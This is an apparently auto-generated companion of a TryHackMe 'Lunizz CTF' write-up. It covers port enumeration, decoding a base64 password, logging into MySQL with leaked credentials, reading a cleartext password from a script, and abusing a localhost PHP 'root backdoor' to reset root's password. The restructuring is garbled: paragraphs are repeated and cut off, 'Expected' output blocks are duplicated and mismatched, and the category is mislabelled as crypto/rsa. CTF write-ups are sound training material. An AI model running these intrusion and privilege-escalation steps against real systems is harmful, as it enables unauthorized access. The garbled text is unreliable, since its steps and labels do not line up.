# Lunizz CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89CB673B7F5FF035`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Lunizz-CTF/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Lunizz-CTF/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Lunizz CTF room, you'll learn: directory enumeration, MySQL enumeration, cracking bcrypt hash with known salt, PHP backdoor in localhost, and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Lunizz CTF room, you'll learn: directory enumeration, MySQL enumeration, cracking bcrypt hash with known salt, PHP backdoor in localhost, and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Lunizz CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 4444
- Port 4444 (command 2)
- Port 4444 (command 3)
- HTTP on Port 80

## Tools

nmap, gobuster, dirb, curl, wget, netcat, socat, python, strings, file, tcpdump, john, openssl

## Phases

### analysis: Port 4444

This looks like a base64 encoded string. We can decode that via base64 -d: Found the password! We can enter the password to login a fake shell? Pretty sure it's a rabbit hole.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# nc -nv $RHOSTS 4444
(UNKNOWN) [{target_ip}] 4444 (?) open
Can you decode this for me?
ZXh0cmVtZXNlY3VyZXJvb3RwYXNzd29yZA==

### analysis: Port 4444 (command 2)

This looks like a base64 encoded string. We can decode that via base64 -d: Found the password! We can enter the password to login a fake shell? Pretty sure it's a rabbit hole.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# echo "ZXh0cmVtZXNlY3VyZXJvb3RwYXNzd29yZA==" | base64 -d            
extremesecurerootpassword

### analysis: Port 4444 (command 3)

This looks like a base64 encoded string. We can decode that via base64 -d: Found the password! We can enter the password to login a fake shell? Pretty sure it's a rabbit hole.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# nc -nv $RHOSTS 4444
(UNKNOWN) [{target_ip}] 4444 (?) open
Can you decode this for me?
ZXh0cmVtZXNlY3VyZXJvb3RwYXNzd29yZA==
extremesecurerootpassword
root@lunizz:# whoami
FATAL ERROR

### analysis: HTTP on Port 80

Gobuster: /whatever: In the /whatever/index.php, looks like we can execute commands: But we currently can't do that. /instructions.txt: Found MySQL credentials!

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# curl http://$RHOSTS/instructions.txt
Made By CTF_SCRIPTS_CAVE (not real)

Thanks for installing our ctf script

#Steps
- Create a mysql user (runcheck:{Redacted})
- Change necessary lines of config.php file

Done you can start using ctf script

#Notes
please do not use default creds (IT'S DANGEROUS) <<<<<<<<<---------------------------- READ THIS LINE PLEASE

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak
[...]
/hidden               (Status: 301) [Size: 313] [--> http://{target_ip}/hidden/]
/index.html           (Status: 200) [Size: 10918]                                
/instructions.txt     (Status: 200) [Size: 339]                                  
/index.html           (Status: 200) [Size: 10918]                                
/server-status        (Status: 403) [Size: 277]                                  
/whatever             (Status: 301) [Size: 315] [--> http://{target_ip}/whatever/]

### analysis: MySQL on Port 3306

Since we have MySQL credentials, we can remotely login to MySQL on the target machine. Enumerating MySQL: Found column run in table runcheck in database runornot.

```bash
MySQL [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| runornot           |
+--------------------+

MySQL [(none)]> use runornot;
[...]

MySQL [runornot]> show tables;
+--------------------+
| Tables_in_runornot |
+--------------------+
| runcheck           |
+--------------------+

MySQL [runornot]> desc runcheck;
+-------+---------+------+-----+---------+-------+
| Field | Type    | Null | Key | Default | Extra |
+-------+---------+------+-----+---------+-------+
| run   | int(11) | YES  |     | NULL    |       |
+-------+---------+------+-----+---------+-------+
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# mysql -uruncheck -p{Redacted} -h $RHOSTS
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MySQL connection id is 13
Server version: 5.7.33-0ubuntu0.18.04.1 (Ubuntu)
[...]

MySQL [(none)]>

### analysis: www-data to adam

Found 2 users: adam and mason. In the root (/) of the Linux filesystem, I found a directory called proct is owned adam, which is very peculiar: Let's take a look at the bcrypt_encryption.py python script! Found adam password in cleartext! wewillROCKYOU. Let's Switch User to adam! But no luck... By running netstat command to list all listening ports, I found port 8080 in opened on localhost: And running command ps aux, it's a PHP web server running on port 8080: It's a root backdoor? Not sure wha

```py
import bcrypt
import base64

passw = "wewillROCKYOU".encode('ascii')
b64str = base64.b64encode(passw)
hashAndSalt = bcrypt.hashpw(b64str, bcrypt.gensalt())
print(hashAndSalt)

#hashAndSalt = b'$2b$12${Redacted}'
#bcrypt.checkpw()
```

**Expected:** www-data@lunizz:/var/www/html/whatever$ cat /etc/passwd | grep /bin/sh
adam:x:1000:1000::/home/adam:/bin/sh
mason:x:1001:1001::/home/mason:/bin/sh
...
www-data@lunizz:/var/www/html/whatever$ ls -lah /
[...]
drwxr-xr-x   3 adam adam 4.0K Feb 28  2021 proct
[...]
...
www-data@lunizz:/var/www/html/whatever$ ls -lahR /proct
ls -lahR /proct
/proct:
total 12K
drwxr-xr-x  3 adam adam 4.0K Feb 28  2021 .
drwxr-xr-x 25 root root 4.0K Mar 25  2021 ..
drwxr-xr-x  2 adam adam 4.0K Feb 28  2021 pass

/proct/pass:
total 12K
drwxr-xr-x 2 adam adam 4.0K Feb 28  2021 .
drwxr-xr-x 3 adam adam 4.0K Feb 28  2021 ..
-rw-r--r-- 1 adam adam  273 Feb 28  2021 bcrypt_encryption.py
...
www-data@lunizz:/var/www/html/whatever$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -                   
[...]
...
www-data@lunizz:/var/www/html/whatever$ ps aux
[...]
root [...] /bin/sh -c php -S 127.0.0.1:8080 -t /root/
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# nano adam.hash

### analysis: www-data to adam (command 2)

Found 2 users: adam and mason. In the root (/) of the Linux filesystem, I found a directory called proct is owned adam, which is very peculiar: Let's take a look at the bcrypt_encryption.py python script! Found adam password in cleartext! wewillROCKYOU. Let's Switch User to adam! But no luck... By running netstat command to list all listening ports, I found port 8080 in opened on localhost: And running command ps aux, it's a PHP web server running on port 8080: It's a root backdoor? Not sure wha

Documented artifact:
www-data@lunizz:/var/www/html/whatever$ su adam
Password:

su: Authentication failure

**Expected:** www-data@lunizz:/var/www/html/whatever$ cat /etc/passwd | grep /bin/sh
adam:x:1000:1000::/home/adam:/bin/sh
mason:x:1001:1001::/home/mason:/bin/sh
...
www-data@lunizz:/var/www/html/whatever$ ls -lah /
[...]
drwxr-xr-x   3 adam adam 4.0K Feb 28  2021 proct
[...]
...
www-data@lunizz:/var/www/html/whatever$ ls -lahR /proct
ls -lahR /proct
/proct:
total 12K
drwxr-xr-x  3 adam adam 4.0K Feb 28  2021 .
drwxr-xr-x 25 root root 4.0K Mar 25  2021 ..
drwxr-xr-x  2 adam adam 4.0K Feb 28  2021 pass

/proct/pass:
total 12K
drwxr-xr-x 2 adam adam 4.0K Feb 28  2021 .
drwxr-xr-x 3 adam adam 4.0K Feb 28  2021 ..
-rw-r--r-- 1 adam adam  273 Feb 28  2021 bcrypt_encryption.py
...
www-data@lunizz:/var/www/html/whatever$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -                   
[...]
...
www-data@lunizz:/var/www/html/whatever$ ps aux
[...]
root [...] /bin/sh -c php -S 127.0.0.1:8080 -t /root/
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# nano adam.hash

### analysis: www-data to adam (command 3)

Found 2 users: adam and mason. In the root (/) of the Linux filesystem, I found a directory called proct is owned adam, which is very peculiar: Let's take a look at the bcrypt_encryption.py python script! Found adam password in cleartext! wewillROCKYOU. Let's Switch User to adam! But no luck... By running netstat command to list all listening ports, I found port 8080 in opened on localhost: And running command ps aux, it's a PHP web server running on port 8080: It's a root backdoor? Not sure wha

Documented artifact:
www-data@lunizz:/var/www/html/whatever$ curl http://localhost:8080/    
**********************************************************
*                Mason's Root Backdoor                   *
*                                                        *
*   Please Send Request (with "password" and "cmdtype")  *
*                                                        *
**********************************************************
-------------CMD TYPES-------------
lsla
reboot
passwd

**Expected:** www-data@lunizz:/var/www/html/whatever$ cat /etc/passwd | grep /bin/sh
adam:x:1000:1000::/home/adam:/bin/sh
mason:x:1001:1001::/home/mason:/bin/sh
...
www-data@lunizz:/var/www/html/whatever$ ls -lah /
[...]
drwxr-xr-x   3 adam adam 4.0K Feb 28  2021 proct
[...]
...
www-data@lunizz:/var/www/html/whatever$ ls -lahR /proct
ls -lahR /proct
/proct:
total 12K
drwxr-xr-x  3 adam adam 4.0K Feb 28  2021 .
drwxr-xr-x 25 root root 4.0K Mar 25  2021 ..
drwxr-xr-x  2 adam adam 4.0K Feb 28  2021 pass

/proct/pass:
total 12K
drwxr-xr-x 2 adam adam 4.0K Feb 28  2021 .
drwxr-xr-x 3 adam adam 4.0K Feb 28  2021 ..
-rw-r--r-- 1 adam adam  273 Feb 28  2021 bcrypt_encryption.py
...
www-data@lunizz:/var/www/html/whatever$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -                   
[...]
...
www-data@lunizz:/var/www/html/whatever$ ps aux
[...]
root [...] /bin/sh -c php -S 127.0.0.1:8080 -t /root/
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Lunizz-CTF]
└─# nano adam.hash

### analysis: adam to mason

In the Desktop directory of adam's home directory, there is a weird txt file: This google map link brings me to a place: And the place name is the mason's password! Let's Switch User to mason! (All small captial letters and no space.) I'm mason! user.txt:

Documented artifact:
adam@lunizz:~/Desktop/.archive$ cat to_my_best_friend_adam.txt 
do you remember our place 
i love there it's soo calming
i will make that lights my password

--

https://www.google.com/maps/@{Redacted}

**Expected:** adam@lunizz:~/Desktop/.archive$ su mason
Password: 

$ python3 -c "import pty;pty.spawn('/bin/bash')"
mason@lunizz:/home/adam/Desktop/.archive$ whoami;hostname;id;ip a
mason
lunizz
uid=1001(mason) gid=1001(mason) groups=1001(mason)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:25:e4:9d:4e:89 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2971sec preferred_lft 2971sec
    inet6 fe80::25:e4ff:fe9d:4e89/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: adam to mason (command 2)

In the Desktop directory of adam's home directory, there is a weird txt file: This google map link brings me to a place: And the place name is the mason's password! Let's Switch User to mason! (All small captial letters and no space.) I'm mason! user.txt:

Documented artifact:
mason@lunizz:~$ cat /home/mason/user.txt 
<REDACTED_FLAG>

**Expected:** adam@lunizz:~/Desktop/.archive$ su mason
Password: 

$ python3 -c "import pty;pty.spawn('/bin/bash')"
mason@lunizz:/home/adam/Desktop/.archive$ whoami;hostname;id;ip a
mason
lunizz
uid=1001(mason) gid=1001(mason) groups=1001(mason)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:25:e4:9d:4e:89 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2971sec preferred_lft 2971sec
    inet6 fe80::25:e4ff:fe9d:4e89/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: mason to root

Did you still remember the port 8080 in localhost? Since now we now mason password, we may interact with this backdoor, as it needs a password. Also, we don't know it needs a GET request or a POST request. Let's try GET request first: Nope. Maybe POST request? Yes!! The POST request works! Hmm... What if I use the passwd command type? Changed password for user root? Let's Switch User to root: I'm root! :D

Documented artifact:
mason@lunizz:~$ curl http://localhost:8080/
**********************************************************
*                Mason's Root Backdoor                   *
*                                                        *
*   Please Send Request (with "password" and "cmdtype")  *
*                                                        *
**********************************************************
-------------CMD TYPES-------------
lsla
reboot
passwd

**Expected:** mason@lunizz:~$ curl 'http://localhost:8080' -X POST -d 'password=<REDACTED_SECRET>'
total 44
drwx------  6 root root 4096 Feb 28  2021 .
drwxr-xr-x 25 root root 4096 Mar 25  2021 ..
lrwxrwxrwx  1 root root    9 Feb 10  2021 .bash_history -> /dev/null
-rw-r--r--  1 root root 3771 Feb 10  2021 .bashrc
drwx------  3 root root 4096 Feb 12  2021 .cache
drwx------  3 root root 4096 Feb 12  2021 .gnupg
-rw-r--r--  1 root root 1044 Feb 28  2021 index.php
drwxr-xr-x  3 root root 4096 Feb  9  2021 .local
lrwxrwxrwx  1 root root    9 Feb 11  2021 .mysql_history -> /dev/null
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r-----  1 root root   38 Feb 28  2021 r00t.txt
-rw-r--r--  1 root root   66 Feb 28  2021 .selected_editor
drwx------  2 root root 4096 Feb  9  2021 .ssh
**********************************************************
*                Mason's Root Backdoor                   *
*                                                        *
*   Please Send Request (with "passwor
...
mason@lunizz:~$ su root
Password: 
<REDACTED_SECRET> whoami;hostname;id;ip a
root
lunizz
uid=0(root) gid=0(root) groups=0(root)
[...]
2: eth0:  mtu 9001 qd

### analysis: mason to root (command 2)

Did you still remember the port 8080 in localhost? Since now we now mason password, we may interact with this backdoor, as it needs a password. Also, we don't know it needs a GET request or a POST request. Let's try GET request first: Nope. Maybe POST request? Yes!! The POST request works! Hmm... What if I use the passwd command type? Changed password for user root? Let's Switch User to root: I'm root! :D

Documented artifact:
mason@lunizz:~$ curl 'http://localhost:8080?password=<REDACTED_SECRET>'
**********************************************************
*                Mason's Root Backdoor                   *
*                                                        *
*   Please Send Request (with "password" and "cmdtype")  *
*                                                        *
**********************************************************
-------------CMD TYPES-------------
lsla
reboot
passwd

**Expected:** mason@lunizz:~$ curl 'http://localhost:8080' -X POST -d 'password=<REDACTED_SECRET>'
total 44
drwx------  6 root root 4096 Feb 28  2021 .
drwxr-xr-x 25 root root 4096 Mar 25  2021 ..
lrwxrwxrwx  1 root root    9 Feb 10  2021 .bash_history -> /dev/null
-rw-r--r--  1 root root 3771 Feb 10  2021 .bashrc
drwx------  3 root root 4096 Feb 12  2021 .cache
drwx------  3 root root 4096 Feb 12  2021 .gnupg
-rw-r--r--  1 root root 1044 Feb 28  2021 index.php
drwxr-xr-x  3 root root 4096 Feb  9  2021 .local
lrwxrwxrwx  1 root root    9 Feb 11  2021 .mysql_history -> /dev/null
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r-----  1 root root   38 Feb 28  2021 r00t.txt
-rw-r--r--  1 root root   66 Feb 28  2021 .selected_editor
drwx------  2 root root 4096 Feb  9  2021 .ssh
**********************************************************
*                Mason's Root Backdoor                   *
*                                                        *
*   Please Send Request (with "passwor
...
mason@lunizz:~$ su root
Password: 
<REDACTED_SECRET> whoami;hostname;id;ip a
root
lunizz
uid=0(root) gid=0(root) groups=0(root)
[...]
2: eth0:  mtu 9001 qd

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Lunizz-CTF/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Lunizz-CTF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
